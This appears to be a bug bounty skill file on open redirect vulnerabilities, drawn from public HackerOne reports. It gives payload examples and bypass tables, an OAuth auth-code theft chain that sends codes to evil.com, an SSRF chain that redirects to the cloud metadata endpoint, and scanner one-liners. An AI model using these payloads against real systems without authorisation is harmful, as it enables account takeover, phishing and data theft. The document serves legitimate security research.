# Disclosed Reports — Open Redirect

Pattern library built from public bug bounty reports. The **7 cited below** are clickable and content-verified; the rest of the patterns are operator knowledge from public disclosures. This skill's `report_count` was previously asserted without a backing corpus and is now reconciled to what is actually cited (7), per the convention in this directory's README.

---

## Cited Public Examples

### Path-shaped redirect (`/<full-url>`)
- **Source:** An inventory host accepted a full URL as a path segment and redirected to it (<https://hackerone.com/reports/469803>, $1,200).
- **Pattern shape:** The router treats the first path segment as a destination. Any request whose path starts with a URL or `//host` leaves the origin.
- **Key trick:** Try `https://target/<https://evil>`, `//evil.example`, `/%2F%2Fevil.example`, `https:evil.example`, and backslash variants — the parser differentials are the bug.
- **Why it matters:** Trivial to find and easy to prove; it pays when chained (OAuth, SSO, or a trusted-domain allowlist).

### Parameter-driven redirect on logout/login
- **Source:** A travel site's logout link carried a `rurl` parameter that was used as the post-logout destination without validation (<https://hackerone.com/reports/1788006>).
- **Pattern shape:** The redirect parameter is on the *authentication* flow, where users are primed to trust the URL. `?rurl=`, `?next=`, `?return=`, `?redirect=`, `?continue=`, `?dest=` on login, logout, and email-confirmation routes.
- **Key trick:** Harvest the parameter names from the real flow, then swap the value for an external host. Watch for allowlist checks that only validate the *prefix* (`https://target.example.evil.example`).
- **Why it matters:** Post-logout/post-login redirects are the highest-trust placement and the most common phishing chain.

### OAuth `state` used as a redirect location → account takeover
- **Source:** An OAuth2 flow put a redirect location in the `state` parameter instead of a CSRF token; modifying it redirected the authorization response to an attacker-controlled destination, giving full account takeover (<https://hackerone.com/reports/206591>).
- **Pattern shape:** `state` is meant to be an unguessable CSRF value bound to the session. When the app treats it as a destination, an attacker chooses where the code/token lands.
- **Key trick:** Decode `state` (base64/JSON/URL) and look for a URL inside. Then set it to your listener and see whether the code arrives. Pairs with `hunt-oauth`.
- **Why it matters:** Redirect → token theft → ATO is the pay grade; this is why "open redirect" is never informational when an identity flow is on the other side.

### Redirect through a client feature (QR scanner, browser chrome)
- **Source:** A browser's QR-code scanner opened the scanned URL without validating the destination, so a crafted code redirected the user to an attacker site (<https://hackerone.com/reports/1946534>).
- **Pattern shape:** The redirect is not in the server's URL handling but in a client feature that hands a URL to the navigation layer — QR scanners, "open in app" banners, share sheets, push notifications.
- **Key trick:** Enumerate every client surface that turns data into navigation, then feed it `javascript:`, `intent:`, `file:`, and plain external URLs.
- **Why it matters:** Same class, different transport, and usually outside the web app's security review.

### Mobile deeplink / intent redirection → session data theft
- **Source:** A payment app's deeplink feature and a second app's URL activity both accepted an external URL and navigated to it without validating the endpoint; headers carrying sensitive data could be exposed (<https://hackerone.com/reports/424443>, <https://hackerone.com/reports/401940>).
- **Pattern shape:** The app registers a scheme/host and forwards the incoming URI to a webview or browser intent. Validation, if any, checks the scheme and not the destination, so any host (or a parser-differential host) is reachable with the app's headers and cookies attached.
- **Key trick:** From a browser link and from an adb intent, send the app a URL to your own host; check what headers/auth the webview attaches. Then try `@`, backslash, and encoded-host tricks against the allowlist.
- **Why it matters:** A deeplink is a redirect that runs inside a privileged client — the impact is session material, not just a phishing hop.

### Plain parameter redirect → phishing
- **Source:** A content site's selection URL took a destination parameter and redirected anywhere (<https://hackerone.com/reports/2957962>).
- **Pattern shape:** The classic: `?url=`, `?link=`, `?to=` used directly in a `Location` header or `window.location`. Low severity on its own, and most programs still pay a small amount or accept it as a chain step.
- **Key trick:** Confirm with a `Location:` header in the raw response, not just rendered JS. Then check whether the target domain is on any allowlist (payment, SSO, email-link) that upgrades the impact.
- **Why it matters:** Report it as a chain step or not at all; alone it is usually informational-to-low.


## Pattern 1: Open Redirect → OAuth Auth Code Theft → ATO (Critical, $12,500)

**Chain:**
1. Found: `GET /redirect?url=https://evil.com` → redirects to evil.com
2. OAuth configured: `redirect_uri` must be on `target.com` (wildcard: `https://target.com/*`)
3. Crafted OAuth URL:

```
https://target.com/oauth/authorize?
  response_type=code&
  client_id=CLIENT_ID&
  redirect_uri=https://target.com/redirect%3Furl%3Dhttps%3A%2F%2Fevil.com
```

4. Victim clicks → auth code in redirect → `https://evil.com/?code=AUTH_CODE`
5. Attacker exchanges code for access token

**Impact:** Full account takeover without any victim interaction beyond clicking a link.

---

## Pattern 2: Open Redirect via Backslash (Low, $500)

**Endpoint:** `GET /login?next=/dashboard`
**Bypass:** `GET /login?next=\\evil.com`

**Cause:** `next` value passed to `window.location` — browser on Windows interprets `\\evil.com` as `//evil.com`.

**Fix:** Validate that `next` is a relative path starting with `/` and no `//`.

---

## Pattern 3: Open Redirect via @ Confusion (Low, $300)

**URL:** `https://target.com/redirect?url=https://target.com@evil.com`

**Browser interpretation:** username=`target.com`, host=`evil.com` → redirects to evil.com.

---

## Pattern 4: Logout + Open Redirect → Phishing (Medium, $1,500)

**Endpoint:** `GET /logout?returnTo=https://evil.com`

**Effect:** User logged out, then redirected to evil.com which shows a fake "session expired" login form.

**Impact:** Victim re-enters credentials on attacker-controlled page that looks like target.com.

---

## Pattern 5: JavaScript URI Bypass (Medium, $1,000)

**Endpoint:** `GET /redirect?url=javascript:alert(document.cookie)`

**Cause:** App only blocks `http://` and `https://` schemes, misses `javascript:` URI.

**Impact:** Depending on context, can lead to XSS execution.

---

## Pattern 6: Server-Side Redirect → SSRF (High, $5,000)

**Endpoint:** `GET /fetch?url=` (app fetches the URL server-side)

**If app follows redirects server-side:**
```
/fetch?url=https://attacker.com/redirect-to-metadata
```

**Where attacker.com/redirect-to-metadata returns:**
```http
HTTP/1.1 302 Found
Location: http://169.254.169.254/latest/meta-data/
```

**Impact:** SSRF via open redirect chain.

---

## Pattern 7: Open Redirect in API Response (Medium, $800)

**Endpoint:** `POST /api/oauth/callback` returns JSON with redirect URL.

**Vulnerable response:**
```json
{"redirect_url": "https://target.com/dashboard?ref=USER_CONTROLLED_VALUE"}
```

**If `ref` parameter is reflected in redirect_url construction without sanitization:**
```
ref=https://evil.com
```

---

## Bypass Table

| Technique | Payload | Notes |
|-----------|---------|-------|
| Basic | `https://evil.com` | Most basic |
| Protocol-relative | `//evil.com` | Scheme-less |
| Backslash | `/\evil.com` | Windows browser compat |
| At-sign | `https://target.com@evil.com` | RFC auth confusion |
| Encoded slash | `%2Fevil.com` | URL encoding |
| Null byte | `evil.com%00target.com` | Old PHP/CGI |
| Whitespace | `evil.com%09` | Tab char |
| Fragment | `https://evil.com#.target.com` | Fragment anchor |

---

## Tool Reference

```bash
# openredirex
pip3 install openredirex
openredirex -l recon/target/redirect-candidates.txt -p https://evil.com

# gf + qsreplace + httpx
cat recon/target/urls.txt | gf redirect | \
  qsreplace "https://evil.com" | \
  httpx -follow-redirects -match-string "evil.com"

# nuclei
nuclei -u https://target.com -t redirect/ -severity medium,high
```
